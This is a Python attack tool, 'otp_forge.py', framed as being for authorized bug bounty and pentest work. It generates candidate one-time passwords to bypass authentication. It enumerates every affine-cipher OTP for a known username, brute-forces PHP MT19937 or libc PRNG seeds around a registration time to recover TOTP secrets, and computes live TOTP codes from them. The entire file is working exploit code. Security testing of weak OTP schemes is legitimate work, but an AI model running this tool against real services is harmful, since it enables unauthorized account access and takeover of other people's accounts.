#!/usr/bin/env python3
"""OTP candidate generation for authorized bug bounty / pentest targets.

Modes:
  affine    Enumerate the 12 x 26 = 312 affine-cipher OTPs for a known username.
  php-srand Recover candidate TOTP secrets from a seeded PRNG (PHP MT19937 or libc).

Candidates are written at mode 0600; stdout only carries counts and paths.

    python3 otp_forge.py affine --username timothy --out otp/affine.txt
    python3 otp_forge.py php-srand --time 2015-11-28T21:21:00Z --totp \
      --out otp/totp-candidates.tsv
"""

from __future__ import annotations

import argparse
import base64
import ctypes
import hashlib
import hmac
import os
import struct
import sys
import time
from datetime import datetime, timezone
from math import gcd
from pathlib import Path

SKILL = "auth-bypass"
CHARSETS = {
    "base32": "ABCDEFGHIJKLMNOPQRSTUVWXYZ234567",
    "upper": "ABCDEFGHIJKLMNOPQRSTUVWXYZ",
    "lower": "abcdefghijklmnopqrstuvwxyz",
    "alnum": "abcdefghijklmnopqrstuvwxyz0123456789",
    "digits": "0123456789",
}


def write_private(path: Path, lines: list[str]) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    fd = os.open(path, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
    with os.fdopen(fd, "w", encoding="utf-8") as handle:
        handle.write("\n".join(lines) + "\n")
    os.chmod(path, 0o600)


class MT19937:
    """MT19937 with PHP's mt_rand() scaling (no-argument mt_rand() is 31-bit)."""

    def __init__(self, seed: int) -> None:
        self.mt = [0] * 624
        self.index = 624
        self.mt[0] = seed & 0xFFFFFFFF
        for i in range(1, 624):
            prev = self.mt[i - 1]
            self.mt[i] = (1812433253 * (prev ^ (prev >> 30)) + i) & 0xFFFFFFFF

    def _twist(self) -> None:
        for i in range(624):
            y = (self.mt[i] & 0x80000000) | (self.mt[(i + 1) % 624] & 0x7FFFFFFF)
            self.mt[i] = self.mt[(i + 397) % 624] ^ (y >> 1)
            if y & 1:
                self.mt[i] ^= 0x9908B0DF
        self.index = 0

    def next32(self) -> int:
        if self.index >= 624:
            self._twist()
        y = self.mt[self.index]
        self.index += 1
        y ^= y >> 11
        y ^= (y << 7) & 0x9D2C5680
        y ^= (y << 15) & 0xEFC60000
        y ^= y >> 18
        return y & 0xFFFFFFFF

    def php_rand(self) -> int:
        return self.next32() >> 1


def parse_time(value: str) -> int:
    value = value.strip()
    if value.isdigit():
        return int(value)
    text = value[:-1] + "+00:00" if value.endswith("Z") else value
    parsed = datetime.fromisoformat(text)
    if parsed.tzinfo is None:
        parsed = parsed.replace(tzinfo=timezone.utc)
    return int(parsed.timestamp())


def totp(secret: str, at: int | None = None, digits: int = 6, step: int = 30) -> str | None:
    try:
        padded = secret.upper() + "=" * ((8 - len(secret) % 8) % 8)
        key = base64.b32decode(padded)
    except Exception:
        return None
    counter = int((at if at is not None else time.time()) // step)
    digest = hmac.new(key, struct.pack(">Q", counter), hashlib.sha1).digest()
    offset = digest[-1] & 0x0F
    code = (struct.unpack(">I", digest[offset:offset + 4])[0] & 0x7FFFFFFF) % (10 ** digits)
    return f"{code:0{digits}d}"


def affine_candidates(username: str, alphabet: str) -> list[str]:
    if not alphabet:
        raise SystemExit("ERROR: --alphabet is empty")
    size = len(alphabet)
    index = {char: i for i, char in enumerate(alphabet)}
    if any(char not in index for char in username):
        raise SystemExit("ERROR: username contains characters outside --alphabet")
    mults = [m for m in range(1, size) if gcd(m, size) == 1]
    seen: list[str] = []
    seen_set: set[str] = set()
    for mult in mults:
        for add in range(size):
            value = "".join(
                alphabet[(index[char] * mult + add) % size] for char in username
            )
            if value not in seen_set:
                seen_set.add(value)
                seen.append(value)
    return seen


def php_srand_secrets(
    start: int,
    window: int,
    charset: str,
    length: int,
    prng: str,
) -> list[tuple[int, str]]:
    rows: list[tuple[int, str]] = []
    libc = None
    if prng == "libc":
        try:
            libc = ctypes.CDLL("libc.so.6")
            libc.srand.argtypes = [ctypes.c_uint]
            libc.rand.restype = ctypes.c_int
        except OSError as exc:
            raise SystemExit(f"ERROR: cannot load libc: {exc}") from exc
    for seed in range(start, start + window):
        if prng == "libc":
            libc.srand(ctypes.c_uint(seed))
            values = [libc.rand() for _ in range(length)]
        else:
            engine = MT19937(seed)
            values = [engine.php_rand() for _ in range(length)]
        secret = "".join(charset[value % len(charset)] for value in values)
        rows.append((seed, secret))
    return rows


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    sub = parser.add_subparsers(dest="mode", required=True)

    affine = sub.add_parser("affine", help="enumerate affine-cipher OTPs")
    affine.add_argument("--username", required=True)
    affine.add_argument("--alphabet", default=CHARSETS["lower"])
    affine.add_argument("--out", default="")

    seeded = sub.add_parser("php-srand", help="candidate secrets from a seeded PRNG")
    seeded.add_argument("--time", required=True, help="registration time, ISO-8601 or epoch")
    seeded.add_argument("--window", type=int, default=60, help="seconds to enumerate (default 60)")
    seeded.add_argument("--prng", choices=("php-mt", "libc"), default="php-mt")
    seeded.add_argument("--charset", default="base32", help="base32|upper|lower|alnum|digits|<custom>")
    seeded.add_argument("--length", type=int, default=16)
    seeded.add_argument("--totp", action="store_true", help="also compute the current TOTP")
    seeded.add_argument("--totp-at", default="", help="epoch or ISO-8601 time for the TOTP window")
    seeded.add_argument("--out", default="")

    args = parser.parse_args()

    if args.mode == "affine":
        candidates = affine_candidates(args.username, args.alphabet)
        if args.out:
            write_private(Path(args.out), candidates)
            print(f"[{SKILL}] mode=affine username={args.username} "
                  f"candidates={len(candidates)} out={args.out}")
        else:
            for candidate in candidates:
                print(candidate)
        return 0

    start = parse_time(args.time)
    if args.window < 1 or args.window > 86_400:
        raise SystemExit("ERROR: --window must be 1..86400")
    if args.length < 1 or args.length > 128:
        raise SystemExit("ERROR: --length must be 1..128")
    charset = CHARSETS.get(args.charset, args.charset)
    if len(set(charset)) != len(charset):
        raise SystemExit("ERROR: --charset must not contain duplicate characters")

    at = parse_time(args.totp_at) if args.totp_at else int(time.time())
    rows = php_srand_secrets(start, args.window, charset, args.length, args.prng)
    lines = ["# seed\tsecret\ttotp - sensitive, do not commit"]
    for seed, secret in rows:
        code = totp(secret, at) if args.totp else "-"
        lines.append(f"{seed}\t{secret}\t{code or '-'}")

    if args.out:
        write_private(Path(args.out), lines)
        print(f"[{SKILL}] mode=php-srand prng={args.prng} seeds={len(rows)} "
              f"totp={bool(args.totp)} out={args.out}")
    else:
        for line in lines[1:]:
            print(line)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
